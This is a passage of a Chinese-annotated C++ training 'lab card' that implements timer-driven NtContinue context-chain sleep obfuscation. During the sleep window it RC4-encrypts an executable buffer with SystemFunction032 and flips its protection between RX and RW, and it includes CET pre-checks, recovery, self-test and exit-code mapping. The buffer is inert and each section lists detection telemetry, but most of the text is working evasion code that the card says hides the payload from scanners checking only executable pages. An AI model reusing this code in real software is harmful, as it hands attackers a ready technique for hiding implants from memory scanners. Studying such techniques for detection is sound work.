    if (s.hTimer) CancelWaitableTimer(s.hTimer);  // 取消未触发项，移除可能尚未派发的 APC（本卡完成例程为 NULL）
    bool didWork = false, allOk = true;
    if (s.payload && s.pfnSysFunc && s.encrypted != 0) {  // 链中断时仍处于加密态：补做一次 RC4 还原
        LONG st = s.pfnSysFunc(&s.dataU, &s.keyU);
        InterlockedExchange(&s.encrypted, 0);  // 先清标志防重入重复解密；若内容已受损由摘要核对报告
        didWork = true;
        if (st != 0) allOk = false;
    }
    if (s.payload && s.baselineProtect) {  // 统一恢复基线保护（RX 0x20），不依赖中间 protectChanged 标志
        DWORD tmp = 0;
        if (!VirtualProtect(s.payload, s.bytes, s.baselineProtect, &tmp)) allOk = false;
        else {
            InterlockedExchange(&s.protectChanged, 0);
            FlushInstructionCache(GetCurrentProcess(), s.payload, s.bytes);
        }
        didWork = true;
    }
    if (didWork)
        emitLog(allOk ? 2 : 3, allOk ? "WARN" : "ERROR", "recovery.forced", allOk ? 2 : 3,
            std::string(allOk ? "forced recovery applied cleanly (" : "forced recovery partial failure (") + reason + ")");
}

// cleanupSession：幂等清理句柄、载荷、链栈、密钥与 advapi32 引用；若工作线程仍在运行则拒绝释放以防悬垂引用。
void cleanupSession(LabSession& s) {
    if (s.hWorker && !s.workerDone && WaitForSingleObject(s.hWorker, 0) == WAIT_TIMEOUT)
        return;  // 工作线程仍活着：宁可暂不释放，也绝不 CloseHandle 其正在等待的定时器或释放其栈/载荷
    s.workerDone = true;
    if (s.hTimer) { CancelWaitableTimer(s.hTimer); CloseHandle(s.hTimer); s.hTimer = nullptr; }
    if (s.doneEvent) { CloseHandle(s.doneEvent); s.doneEvent = nullptr; }
    if (s.hWorker) { CloseHandle(s.hWorker); s.hWorker = nullptr; }
    if (s.payload) { VirtualFree(s.payload, 0, MEM_RELEASE); s.payload = nullptr; s.bytes = 0; }
    if (s.chainStackMem) { VirtualFree(s.chainStackMem, 0, MEM_RELEASE); s.chainStackMem = nullptr; s.chainStackBase = 0; }
    SecureZeroMemory(s.keyBytes, sizeof(s.keyBytes));  // 清除 16 字节密钥明文残留
    if (!s.rc4Key.empty()) { SecureZeroMemory(&s.rc4Key[0], s.rc4Key.size()); s.rc4Key.clear(); }
    if (s.hAdvapi32) { FreeLibrary(s.hAdvapi32); s.hAdvapi32 = nullptr; s.pfnSysFunc = nullptr; }  // 链全部结束后才减引用
}

// stopWorkerIfNeeded：工作线程超时/卡住时的分级救援；先以 50 ms 相对到期重新武装原计时器放行句柄等待。
// 重武装后链可自行走 StepDecrypt → StepProtRx → StepFinalResume 恢复原上下文；仍卡死才最后手段 TerminateThread。
void stopWorkerIfNeeded(LabSession& s) {
    if (!s.hWorker) { s.workerDone = true; return; }
    if (WaitForSingleObject(s.hWorker, 0) == WAIT_OBJECT_0) { s.workerDone = true; return; }
    InterlockedIncrement(&s.rescueCount);
    emitLog(2, "WARN", "rescue.rearm", 2, "worker exceeded budget; re-arming timer with -50ms relative kick to unblock wait");
    LARGE_INTEGER kick{};
    kick.QuadPart = -50LL * 10000LL;  // -50 ms，同样遵循负值 100 ns 单位，不误写正号
    if (s.hTimer) SetWaitableTimer(s.hTimer, &kick, 0, NULL, NULL, FALSE);
    if (WaitForSingleObject(s.hWorker, 5000) == WAIT_OBJECT_0) { s.workerDone = true; return; }

    emitLog(3, "ERROR", "rescue.terminate", 2, "rearm did not finish own worker; last-resort TerminateThread");
    TerminateThread(s.hWorker, 3);  // 只作用于本进程自建工作线程句柄，绝不触碰任何外部进程线程
    s.workerDone = (WaitForSingleObject(s.hWorker, 3000) == WAIT_OBJECT_0);
}

// RecoveryGuard：作用域守卫；未显式 dismissed 的退出路径一律先收束工作线程，再 forceRecover 和 cleanupSession。
struct RecoveryGuard {
    LabSession& s;
    bool dismissed = false;
    explicit RecoveryGuard(LabSession& sess) : s(sess) {}
    ~RecoveryGuard() {
        if (dismissed) return;  // 正常路径已清理完毕时不再重复操作
        stopWorkerIfNeeded(s);  // 先保证没有线程在访问 hTimer/payload，再做恢复与关闭句柄
        forceRecover(s, "non-normal scope exit");
        cleanupSession(s);
    }
};
```
条件：见卡头前提；`cleanupSession` 与 `forceRecover` 都遵守“工作线程退出优先于句柄关闭和内存释放”；`TerminateThread` 仅作为所有可警告/计时器重武装均失败后的兜底手段，可能遗留该线程 CRT 堆资源但进程随即退出回收。
检测/噪声：`CancelWaitableTimer`/`SetWaitableTimer`（救援时 50 ms 重设）/`CloseHandle`/`VirtualFree` 都会产生对应对象状态变化、句柄关闭与 VAD 释放活动；`TerminateThread` 若发生，会产生内核线程提前终止线索（`Kernel-Process` 线程退出事件），正常成功路径不会出现 `rescue.*` 或 `recovery.forced` 日志。

### 10. 只读 `--selftest` 与链失败错误分类

本段实现只读自检 `runSelftest`（只查询 OS build、页面大小与 CET 策略，核对相对到期换算，不分配/改保护内存、不建计时器/事件/线程、不调用 `NtContinue` 或 `SystemFunction032`）和 `mapStepFailure`（把链内记录的失败步号、Win32 错误码与 NTSTATUS 映射为 D02 退出码 1–4 与短码）。

```cpp
// timer_ntcontinue_sleep.cpp 第 10/12 段：只读 --selftest 与链失败错误分类
// runSelftest：只读核对四层合并结果、OS build 是否支持 HIGH_RESOLUTION、CET 影子栈状态与负相对到期换算。
// 失败抛 CardError（版本不符 E_VERSION(3)、CET 阻断 E_VERIFY(3)）；成功输出 stdout 摘要并记 selftest.ok。
int runSelftest(const Config& c) {
    SYSTEM_INFO si{};
    GetSystemInfo(&si);  // 只读系统信息查询
    if (si.dwPageSize != 4096) throw CardError(3, "E_VERSION", "selftest expects 4 KiB pages on x64");

    DWORD major = 0, minor = 0, build = 0;
    if (!queryOsBuild(major, minor, build)) throw CardError(2, "E_INTERNAL", "selftest failed to query RtlGetVersion");
    DWORD ssFlags = 0; bool ssSupported = false;
    bool ssEnabled = queryShadowStackFlags(ssFlags, ssSupported);
    LONGLONG due = -static_cast<LONGLONG>(c.sleepMs) * 10000LL;
    if (due >= 0) throw CardError(1, "E_ARG", "selftest computed non-negative relative dueTime");

    bool highResSupported = build >= kHighResMinBuild;
    if ((c.timerFlags & CREATE_WAITABLE_TIMER_HIGH_RESOLUTION) && !highResSupported)
        throw CardError(3, "E_VERSION", "selftest: HIGH_RESOLUTION requires Windows 10 1803 build 17134+ (actual build=" +
            std::to_string(build) + ")");
    if (ssEnabled)
        throw CardError(3, "E_VERIFY", "selftest: CET UserShadowStack enabled; forged CONTEXT NtContinue chain would be blocked");

    emitLog(1, "INFO", "selftest.ok", 0, "selftest passed (read-only): os_build=" + std::to_string(build) +
        " timer_flags=" + std::to_string(c.timerFlags) + " sleep_ms=" + std::to_string(c.sleepMs) + " key_len=16");
    std::printf("selftest ok: os_major=%lu os_build=%lu high_res_supported=%d shadow_stack_supported=%d "
        "shadow_stack_flags=%lu timer_flags=%lu sleep_ms=%lu due_100ns=%lld rc4_key_len=16 "
        "page_size=4096 no_alloc_no_timer_no_thread=1\n",
        static_cast<unsigned long>(major), static_cast<unsigned long>(build),
        highResSupported ? 1 : 0, ssSupported ? 1 : 0, static_cast<unsigned long>(ssFlags),
        static_cast<unsigned long>(c.timerFlags), static_cast<unsigned long>(c.sleepMs),
        static_cast<long long>(due));
    return 0;
}

// mapStepFailure：根据工作线程记录的 failedStep（1..6 或 -99/-98）与原始错误码构造对应 CardError。
// 映射原则：VirtualProtect 权限拒绝 E_PERM(4)；参数/相对到期错误 E_ARG(1)；句柄/CONTEXT/Crypto 校验类 E_VERIFY(3)；
// 非权限系统调用失败 E_INTERNAL(2)；只把 NTSTATUS 数值与 Win32 错误码写进消息，不写内存地址。
CardError mapStepFailure(const LabSession& s) {
    LONG fs = s.failedStep;
    if (fs == -99)
        return CardError(3, "E_VERIFY", "NtContinue returned non-zero NTSTATUS: " + std::to_string(s.lastNtStatus) +
            " (context rejected)");
    if (fs == -98)
        return CardError(3, "E_VERIFY", "chain step wrapper returned unexpectedly instead of NtContinue");
    if (fs == 1 || fs == 6) {
        bool perm = (s.win32Err == ERROR_ACCESS_DENIED || s.win32Err == ERROR_NOACCESS);
        return CardError(perm ? 4 : 3, perm ? "E_PERM" : "E_VERIFY",
            "VirtualProtect failed at step " + std::to_string(fs) + ": " + winErr(static_cast<DWORD>(s.win32Err)));
    }
    if (fs == 3) {
        if (s.win32Err == ERROR_INVALID_PARAMETER)
            return CardError(1, "E_ARG", "SetWaitableTimer failed with ERROR_INVALID_PARAMETER (check negative 100ns dueTime)");
        if (s.win32Err == ERROR_ACCESS_DENIED)
            return CardError(4, "E_PERM", "SetWaitableTimer access denied (TIMER_MODIFY_STATE required)");
        return CardError(2, "E_INTERNAL", "SetWaitableTimer failed: " + winErr(static_cast<DWORD>(s.win32Err)));
    }
    if (fs == 4) {
        if (s.win32Err == ERROR_INVALID_HANDLE)
            return CardError(3, "E_VERIFY", "timer handle invalid during wait (ERROR_INVALID_HANDLE=6)");
        return CardError(2, "E_INTERNAL", "WaitForSingleObject(hTimer) unexpected result=" +
            std::to_string(s.lastNtStatus) + " win32=" + std::to_string(s.win32Err));
    }
    if (fs == 2 || fs == 5)
        return CardError(3, "E_VERIFY", "SystemFunction032 failed at step " + std::to_string(fs) +
            " NTSTATUS=" + std::to_string(s.lastNtStatus));
    return CardError(2, "E_INTERNAL", "chain failed with unclassified step=" + std::to_string(fs));
}
```
条件：见卡头前提；`--selftest` 在任何 `VirtualAlloc`/`VirtualProtect`/`CreateWaitableTimerExW`/`CreateEventW`/`CreateThread`/`NtContinue` 调用前完成并返回；`mapStepFailure` 只在工作线程退出后由主线程读取其写入的普通错误字段。
检测/噪声：`--selftest` 只产生可选配置文件读取、`GetModuleHandleW`/`GetProcAddress` 只读导出解析、`GetProcessMitigationPolicy` 只读策略查询与 `stdout`/`stderr` 输出，不创建可等待计时器、不改页保护、不新建线程；CET 开启或旧版系统下自检按预期退出 3。

### 11. 正式运行准备（建计时器、基线 RX 载荷、挂起启动工作线程）与加密窗口采样

本段实现 `prepareLabRun`（在恢复守卫保护下解析导出、做 CET 与 OS build 检查、创建匿名高分辨率计时器与事件、分配基线 RX 载荷和链栈、以 `CREATE_SUSPENDED` 创建工作线程并放行）和 `sampleAndAwaitChain`（主线程以 50 ms 切片等待工作线程句柄，在 `encrypted && protectChanged` 窗口内只读计算页保护与实际香农熵，超预算则调用计时器重武装救援）。

```cpp
// timer_ntcontinue_sleep.cpp 第 11/12 段：正式运行准备与加密窗口采样
// prepareLabRun：把配置写入会话、解析导出、检查 CET/版本、创建计时器与事件、准备 RX 载荷并启动挂起工作线程。
// 调用方已在调用前构造 RecoveryGuard，故本函数任一步抛异常都会触发幂等恢复与清理；不在此自己吞异常。
void prepareLabRun(const Config& c, LabSession& s) {
    s.sleepMs = c.sleepMs; s.timerFlags = c.timerFlags; s.payloadSize = c.payloadSize;
    s.rc4Key = c.rc4Key;  // 运行时注入到会话，编译进源码的只有默认测试宏
    resolveExports(s);    // 先解析 SystemFunction032/NtContinue，确保后续恢复守卫也有解密能力

    DWORD major = 0, minor = 0, build = 0;
    queryOsBuild(major, minor, build);  // 查询失败时 build 保持 0，后续 CreateWaitableTimerExW 仍给出真实错误
    DWORD ssFlags = 0; bool ssSupported = false;
    bool ssEnabled = queryShadowStackFlags(ssFlags, ssSupported);
    emitLog(1, "INFO", "mitigation.checked", 0, "precheck: os_build=" + std::to_string(build) +
        " shadow_stack_flags=" + std::to_string(ssFlags));  // 不打印进程或模块地址

    if (ssEnabled)  // 硬件用户影子栈开启：伪造 CONTEXT 改 Rip/Rsp 会被 #CP 拒绝，预检拒绝不付代价
        throw CardError(3, "E_VERIFY", "CET UserShadowStack enabled (EnableUserShadowStack=1): forged CONTEXT rejected");

    createTimerAndEvent(s);  // HIGH_RESOLUTION 在旧系统上的 ERROR_INVALID_PARAMETER 在此处真实触发并分类
    preparePayload(s);       // 分配惰性图样缓冲并切到 PAGE_EXECUTE_READ，同时分配 64 KiB 私有链栈
    char eb[32]; std::snprintf(eb, sizeof(eb), "%.2f", s.origEntropy);
    emitLog(1, "INFO", "payload.prepared", 0, std::string("demo buffer baseline Protect=0x20 plaintext_entropy=") + eb, nullptr,
        static_cast<long long>(s.bytes));

    DWORD tid = 0;
    s.hWorker = CreateThread(nullptr, 0, ChainWorkerProc, &s, CREATE_SUSPENDED, &tid);  // 先挂起以便日志顺序确定
    if (!s.hWorker) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2, e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
            "CreateThread failed: " + winErr(e));
    }
    emitLog(1, "INFO", "chain.started", 0, "worker resumed; launching chain via NtContinue(&ropCtx[0], FALSE)");
    if (ResumeThread(s.hWorker) == static_cast<DWORD>(-1))  // 放行工作线程进入 RunContextChainOnWorker
        throw CardError(2, "E_INTERNAL", "ResumeThread failed: " + winErr(GetLastError()));
}

// sampleAndAwaitChain：主线程观察采样循环；每 50 ms 醒来一次，直到工作线程退出（hWorker 变信号态）。
// 采样期间载荷处于 PAGE_READWRITE（可读不可执行）且未被写入（链正阻塞在计时器等待），只读计算熵安全无竞争。
void sampleAndAwaitChain(const Config& c, LabSession& s, bool& windowObserved,
                         double& windowEntropy, DWORD& obsProtect) {
    ULONGLONG deadline = GetTickCount64() + static_cast<ULONGLONG>(c.sleepMs) + 30000ULL;  // 30 s 超时余量
    bool loggedWindow = false;
    while (true) {
        DWORD wr = WaitForSingleObject(s.hWorker, 50);  // 主线程只等自己的 hWorker，不与链争用 hTimer
        if (wr == WAIT_OBJECT_0) { s.workerDone = true; break; }  // 工作线程已退出，内核同步保证写入可见
        if (wr != WAIT_TIMEOUT) throw CardError(2, "E_INTERNAL", "WaitForSingleObject(hWorker) failed: " + winErr(GetLastError()));

        // 工作线程仍在运行：若链当前处于「已加密且已改 RW」窗口，核对 VirtualQuery 后只读计算一次熵。
        if (s.encrypted != 0 && s.protectChanged != 0 && s.payload) {
            MEMORY_BASIC_INFORMATION mbi{};
            if (VirtualQuery(s.payload, &mbi, sizeof(mbi)) == sizeof(mbi) && mbi.Protect == PAGE_READWRITE &&
                mbi.State == MEM_COMMIT) {
                double ent = shannonEntropy(s.payload, s.bytes);
                obsProtect = mbi.Protect;
                if (ent > windowEntropy) windowEntropy = ent;
                windowObserved = true;
                if (!loggedWindow) {
                    loggedWindow = true;
                    char eb[32]; std::snprintf(eb, sizeof(eb), "%.2f", ent);
                    emitLog(1, "INFO", "window.observed", 0, std::string("sampled encrypted RW window: Protect=0x04 entropy=") + eb,
                        nullptr, static_cast<long long>(s.bytes));
                }
            }
        }
        if (GetTickCount64() > deadline) {  // 超过 sleepMs+30s 预算：进入分级救援（内部自记 rescueCount）
            stopWorkerIfNeeded(s);
            break;
        }
    }
}
```
条件：见卡头前提；正式运行默认每进程执行一轮后退出；采样间隔固定 50 ms，若 `<SLEEP_MS>` 设为下限 50 ms，可能采样不到完整加密窗口（链完成得比第一次切片唤醒更快），程序仍可正常成功退出但 `window_observed=0`（属预期采样边界，见收尾说明）。
检测/噪声：主线程对同一进程反复 `VirtualQuery` 并读取载荷页内容，会被高精度内存扫描/ETW 观察到只读访问，但不改保护；采样得到的是程序自观测数据，与 ETW-TI 或外部 pe-sieve 报告的页枚举规则不同——睡眠窗口内载荷是 RW 非执行页，外部只扫 RX/RWX 的扫描器会跳过它。

### 12. 恢复后核验、整卡编排入口与 `main` 错误码出口

本段实现恢复后的 `verifyCompletedChain`（检查 `resumedSavedCtx`、超时救援、失败步号、`oldProt1/oldProt2` 翻转证据、逐页 RX 与明文摘要一致），`runLab`（构造恢复守卫、串联准备/采样/核验/正常清理并输出 `stdout` 与 JSONL 汇总），`run` 与 `main`（统一把 `CardError`、标准异常与未知异常映射为退出码 0–4 和 `fatal` 日志）。

```cpp
// timer_ntcontinue_sleep.cpp 第 12/12 段：恢复后核验、整卡编排与 main 错误码出口
// verifyCompletedChain：在确认工作线程退出后核验链确实完整运行并恢复原状；失败抛 CardError 触发守卫回滚。
void verifyCompletedChain(LabSession& s) {
    if (!s.workerDone) throw CardError(2, "E_INTERNAL", "worker not confirmed exited before verification");
    if (s.rescueCount > 0)  // 触发过超时重武装/终止救援：即使恢复成功也不报 E_OK，返回 E_TIMEOUT(2)
        throw CardError(2, "E_TIMEOUT", "chain exceeded deadline and required timer rearm rescue");
    if (s.failedStep != 0) throw mapStepFailure(s);  // 链内步骤短路回 savedCtx：按记录的具体步号分类错误
    if (s.resumedSavedCtx != 1) throw CardError(2, "E_INTERNAL", "worker exited without resuming savedCtx via NtContinue");

    if (s.encrypted != 0 || s.protectChanged != 0)
        throw CardError(3, "E_VERIFY", "chain finished but encrypted/protectChanged flags not cleared");
    if (s.oldProt1 != PAGE_EXECUTE_READ || s.oldProt2 != PAGE_READWRITE)
        throw CardError(3, "E_VERIFY", "VirtualProtect oldProtect evidence mismatch (expected old1=0x20 old2=0x04)");
    if (fnv1a64(s.payload, s.bytes) != s.origHash)
        throw CardError(3, "E_VERIFY", "post-decrypt FNV-1a hash differs from pre-chain plaintext");
    for (SIZE_T off = 0; off < s.bytes; off += 4096) {  // 逐页确认最终保护确为清单要求的 PAGE_EXECUTE_READ
        MEMORY_BASIC_INFORMATION mbi{};
        if (VirtualQuery(s.payload + off, &mbi, sizeof(mbi)) != sizeof(mbi) || mbi.Protect != PAGE_EXECUTE_READ)
            throw CardError(3, "E_VERIFY", "post-chain page Protect is not PAGE_EXECUTE_READ");
    }
    long long span = (s.wakeTick >= s.armTick) ? static_cast<long long>(s.wakeTick - s.armTick) : 0;
    emitLog(1, "INFO", "verify.ok", 0, "resumed savedCtx: RX 0x20 restored per page and plaintext hash match",
        nullptr, static_cast<long long>(s.bytes), span);
}

// runLab：整轮编排。guard 覆盖所有部分初始化与异常出口；只有正常清理完成后才 dismissed。
void runLab(const Config& c) {
    LabSession& s = g_session;
    RecoveryGuard guard(s);
    prepareLabRun(c, s);
    bool windowObserved = false; double windowEntropy = 0.0; DWORD obsProtect = 0;
    sampleAndAwaitChain(c, s, windowObserved, windowEntropy, obsProtect);
    verifyCompletedChain(s);

    // 在释放资源前把 stdout 摘要所需的数值格式化到本地字符串，随后正常清理并豁免守卫。
    char ebuf[32]; std::snprintf(ebuf, sizeof(ebuf), "%.2f", windowEntropy);
    std::string summary = "timer-ntcontinue chain ok: timer_flags=" + std::to_string(s.timerFlags) +
        " sleep_ms=" + std::to_string(s.sleepMs) + " old_prot1=0x20 old_prot2=0x04 protect_after=0x20" +
        " hash_match=1 resumed_saved_ctx=1 window_observed=" + (windowObserved ? "1" : "0") +
        " window_max_entropy=" + (windowObserved ? std::string(ebuf) : std::string("n/a")) +
        " no_payload_executed=1";
    cleanupSession(s);
    guard.dismissed = true;
    emitLog(1, "INFO", "chain.ok", 0, "chain ok: decrypted, RX restored, handles closed and buffers freed");
    std::printf("%s\n", summary.c_str());
}

// run：检查页大小后解析命令行、加载四层配置，按 --selftest 或正式模式分发；返回 D02 退出码。
int run(int argc, char** argv) {
    SYSTEM_INFO si{};
    GetSystemInfo(&si);
    if (si.dwPageSize != 4096) throw CardError(3, "E_VERSION", "expected 4096-byte page size on Windows x64");
    Options o = parseArgs(argc, argv);  // --help 在其中打印用法并以 0 退出
    Config c = loadConfig(o);           // 四层合并与严格校验；不通过时不触及载荷/计时器
    if (o.selftest) return runSelftest(c);
    runLab(c);
    return 0;
}
}  // namespace

// main：程序唯一入口；把受控 CardError、C++ 标准异常与未知异常统一转换为 stderr fatal JSON 行与 0–4 退出码。
int main(int argc, char** argv) {
    try {
        return run(argc, argv);
    } catch (const CardError& e) {
        std::string err = std::string(e.shortCode) + ": " + e.detail;  // 形如 E_VERSION: ...，不含密钥/地址
        emitLog(3, "ERROR", "fatal", e.code, "aborted with controlled error", err.c_str());
        return e.code;  // 此时 runLab 内 RecoveryGuard 已先于本 catch 完成工作线程收束、解密与资源释放
    } catch (const std::exception& e) {
        emitLog(3, "ERROR", "fatal", 2, "aborted with standard exception", e.what());
        return 2;  // E_INTERNAL
    } catch (...) {
        emitLog(3, "ERROR", "fatal", 2, "aborted with unknown exception");
        return 2;  // E_INTERNAL：CET 快速失败(0xC0000409)等硬终止不保证能走到这里，须靠靶场快照/重启回滚
    }
}
```
条件：见卡头前提；`main` 的 `catch` 均运行在主线程真实栈上（链步骤失败已先通过 `NtContinue(&savedCtx)` 回到工作线程原栈，再由工作线程函数正常返回到主线程等待点）；`cleanupSession` 与 `RecoveryGuard` 保证正常与受控失败路径都不遗留计时器句柄或已分配内存。
检测/噪声：`chain.ok`/`fatal`/`stdout` 均为本程序输出而非系统遥测；正常路径以 `VirtualFree(MEM_RELEASE)` 释放私有载荷与链栈并关闭计时器句柄，异常恢复路径额外产生一次或多次 `NtProtectVirtualMemory` 与 `recovery.forced` 记录，进程退出后由内核回收残留句柄表项。

## 预期行为与失败分支

**正常预期（默认 `<SLEEP_MS>=2000`、`<TIMER_FLAGS>=2`、`<RC4_KEY>=cskf-lab-key0001`、`<CONFIG_FILE>=./cskf.json` 不存在或按示例填写）**：

1. `run()` 先核对 4096 字节页大小，再按“命令行 > `CSKF_*` 环境变量 > JSON > 编译期默认宏”合并并校验配置；配置错误在任何 `VirtualAlloc`/计时器创建前失败退出。
2. `prepareLabRun` 查询 `RtlGetVersion` 得到 `build >= 17134`（`timer_flags` 含 `0x2` 时若 `build < 17134` 会在下一步 `CreateWaitableTimerExW` 处以 `ERROR_INVALID_PARAMETER` 拒绝），读 `ProcessUserShadowStackPolicy` 确认 `flags & 1 == 0`（输出 `mitigation.checked`），随后 `createTimerAndEvent` 创建匿名 `WaitableTimer` 与辅助手动重置事件 `doneEvent`（`timer.created`），再 `preparePayload` 用 `VirtualAlloc` 分配惰性测试载荷（起始 RW 写 `MZ` 与图样后切到 RX）与 64 KiB 私有链栈（`payload.prepared`），最后以 `CREATE_SUSPENDED` 创建预挂起工作线程并 `ResumeThread` 放行（`chain.started`）。
3. 工作线程先过 `verifyChainPreconditions`（页属性、排除区、`GetHandleInformation` 句柄有效），再 `RtlCaptureContext(&savedCtx)` 捕获入口对齐（`Rsp % 16 == 8`）的真实上下文；`chainPhase` 首次为 0 时构造 7 份 `ropCtx` 并执行链首 `NtContinue(&ropCtx[0], FALSE)`。
4. 链上 6 个执行包装器与 1 个链尾恢复节点依次完成：`StepProtRw`（RX `0x20`→RW `0x04`，`oldProt1` 记为 `0x20`）→ `StepEncrypt`（`SystemFunction032` 第一次调用，载荷变为高熵密文）→ `StepArmTimer`（`SetWaitableTimer(hTimer, &dueTime(-sleepMs*10000), 0, NULL, NULL, FALSE)`）→ `StepWaitTimer`（`WaitForSingleObject(hTimer, INFINITE)` 非告警句柄等待，到期唤醒）→ `StepDecrypt`（同参 `SystemFunction032` 第二次调用还原明文）→ `StepProtRx`（恢复 `PAGE_EXECUTE_READ`，`oldProt2` 记为 `0x04`）→ `StepFinalResume` 调 `NtContinue(&savedCtx, FALSE)`。
5. 工作线程在 `RunContextChainOnWorker` 捕获点之后以 `chainPhase != 0` 继续，置 `resumedSavedCtx=1` 并正常 `return`；主线程在 50 ms 切片 `WaitForSingleObject(s.hWorker, 50)` 期间若遇到 `encrypted && protectChanged` 且页保护为 RW，则只读采样香农熵、累计最大值（`windowEntropy`），并全程只写一次 `window.observed`。工作线程退出后 `verifyCompletedChain` 通过，`cleanupSession` 依次关闭句柄、释放载荷与链栈、`SecureZeroMemory` 清零密钥并 `FreeLibrary` 释放 `advapi32` 引用，随后输出 `chain.ok` 与一行 `stdout` 摘要并以退出码 `0` 结束。典型 `stdout` 形态（数值随运行浮动）：

   `timer-ntcontinue chain ok: timer_flags=2 sleep_ms=2000 old_prot1=0x20 old_prot2=0x04 protect_after=0x20 hash_match=1 resumed_saved_ctx=1 window_observed=1 window_max_entropy=7.95 no_payload_executed=1`

6. `--selftest` 预期退出码 `0` 且 `stdout` 含 `selftest ok:` 与 `no_alloc_no_timer_no_thread=1`；在 `build < 17134` 且请求 `HIGH_RESOLUTION` 时预期退出码 `3`（`E_VERSION`），在 CET 用户影子栈开启时预期退出码 `3`（`E_VERIFY`）。

**失败分支对照表（与代码实际返回一致，参数均为自造测试条件）**：

| 失败分支 | 触发条件与系统返回 | 程序内处理路径 | 退出码 / 短码与可见记录 |
| --- | --- | --- | --- |
| `HIGH_RESOLUTION` 不支持 | `<TIMER_FLAGS>` 含 `0x2`，系统在 Win10 1803（build 17134）之前，`CreateWaitableTimerExW` 返回 `NULL` 且 `GetLastError()=ERROR_INVALID_PARAMETER (87)` | `createTimerAndEvent` 识别“带 `0x2` + 87”组合，尚未分配载荷与创建线程即抛错；`RecoveryGuard` 兜底释放已建部分资源 | `3 / E_VERSION`；`stderr` 写 `fatal` JSON 行；`--selftest` 在同条件下也只读返回 `3 / E_VERSION` |
| `dwFlags` 未知位/取值非法 | `<TIMER_FLAGS>` 为 `4` 等 `0..3` 之外值（配置阶段拒绝），或外部修改源码传未公开位使系统返回 `ERROR_INVALID_PARAMETER` | 配置阶段 `loadConfig` 直接拒绝；若绕过配置进入 `createTimerAndEvent` 且不带 `0x2`，按参数错误分类 | `1 / E_ARG`（不带 `0x2` 的 `ERROR_INVALID_PARAMETER`）；权限拒绝 `ERROR_ACCESS_DENIED` 则为 `4 / E_PERM` |
| 相对到期时间正负/100 ns 单位写错 | 正常代码固定 `-sleepMs*10000LL` 且入链前断言 `< 0`；若改源码漏负号、乘 `1000` 或漏乘 `10000` | 漏负号或数值过小：`dueTime` 变成 1601 年附近绝对时刻或极短相对值，计时器立即到期，链“秒通”但无真实睡眠窗口，`window_observed=0`；乘 `1000`：等待缩短为 1/10（2000 ms→200 ms），50 ms 采样仍大概率命中；漏乘 `10000`（传 `-sleepMs`）：只等 `sleepMs×0.1 µs`（2000 ms→0.2 ms），必错过采样；数值异常拉长导致超过 `sleepMs+30000 ms` 预算：主线程重武装 `-50 ms` 计时器放行，链恢复后由 `verifyCompletedChain` 判救援失败 | 单位/正负错本身不报 `ERROR_INVALID_PARAMETER`（负相对值在语义上合法）；参数被改为非负且系统拒绝时 `SetWaitableTimer` 步 3 返回 `1 / E_ARG`（87）或 `4 / E_PERM`（缺 `TIMER_MODIFY_STATE`）或 `2 / E_INTERNAL`（其他错误）；触发超时重武装最终报 `2 / E_TIMEOUT`（记 `rescue.rearm`） |
| CET 用户影子栈拒绝伪造 `CONTEXT` | 硬件与进程策略开启 `EnableUserShadowStack`（`ProcessUserShadowStackPolicy.Flags & 1`），或组策略强制开启 | 预检在创建计时器与线程**之前**抛错，`--selftest` 同样报拒绝；若系统未在策略查询中暴露但硬件影子栈在运行中捕获 `Rip`/`Rsp` 不匹配，会产生 `#CP` 或快速失败（常见 `0xC0000409`），C++ `catch` 不保证可恢复 | 预检路径：`3 / E_VERIFY`（`mitigation.checked` 后接 `fatal`，无载荷分配）；硬快速失败路径：进程直接终止，由 OS 回收全部句柄与内存，教学靶机靠 VM 快照恢复（见清理与回滚） |
| `NtContinue` 返回非 0 `NTSTATUS` 或包装器意外返回 | `Rip`/`Rsp`/标志位/对齐被外部破坏、内核策略拒绝该上下文恢复 | `ChainJump`/`ChainUnexpectedReturn` 不把失败当正常 `ret`：记录 `lastNtStatus`、`failedStep=-99`（或 `-98`），置完成信号后 `ExitThread(2)` 仅结束自建工作线程；主线程确认 `hWorker` 退出后走 `forceRecover` | `3 / E_VERIFY`；主线程兜底解密并恢复 RX（`recovery.forced`），随后释放资源 |
| 定时器/事件/句柄未保持有效 | `hTimer` 在等待前已关闭、等待途中被并发 `CloseHandle`，或句柄值被新内核对象复用；`dwDesiredAccess` 缺 `TIMER_MODIFY_STATE`/`SYNCHRONIZE` | 入链前 `GetHandleInformation` 预检失败不启动链；等待中句柄失效使 `WaitForSingleObject` 返回 `WAIT_FAILED (0xFFFFFFFF)`、`GetLastError()=ERROR_INVALID_HANDLE (6)`，`StepWaitTimer` 短路回 `savedCtx` 由主线程恢复现场 | 入链前预检：`3 / E_VERIFY`；等待中 87/6：步 4 句柄无效返回 `3 / E_VERIFY`（其他 `WAIT_FAILED` 返回 `2 / E_INTERNAL`）；`SetWaitableTimer` 权限不足返回 `4 / E_PERM`；`CancelWaitableTimer` 不能当作唤醒手段（见清理与回滚） |
| 页保护切换失败（权限、ACG 或未提交页） | `VirtualProtect` 步 1/步 6 失败：`ERROR_ACCESS_DENIED (5)`、`ERROR_NOACCESS (998)`，或启用进程 ACG（Arbitrary Code Guard，禁止动态代码页改可执行属性）等策略 | 包装器先查 `VirtualProtect` 返回值，失败**不执行后续 RC4 写页**，直接记 `failedStep` 与 `win32Err` 后 `NtContinue(&savedCtx)` 回原栈；`RecoveryGuard` 幂等尝试恢复并 `VirtualQuery` 复核 | 权限类 `5/998`：`4 / E_PERM`；其他非权限失败（含策略性拒绝的常见错误码）：`3 / E_VERIFY`；步 1 失败时页仍保持原保护，不会向 RX 页强写密文 |
| `SystemFunction032` 非零返回 | `advapi32.dll` 导出缺失或加密/解密步返回非 0 `NTSTATUS` | 导出缺失在 `resolveExports` 预检时报错；链内步 2/5 失败短路回 `savedCtx`；若加密已成功而后续步失败，`forceRecover` 在主线程原栈上补做同密钥 RC4 解密并恢复基线保护 | 导出缺失：`3 / E_VERSION`；链内步 2/5 失败：`3 / E_VERIFY`（附步号与 `NTSTATUS`）；兜底恢复事件为 `recovery.forced` |
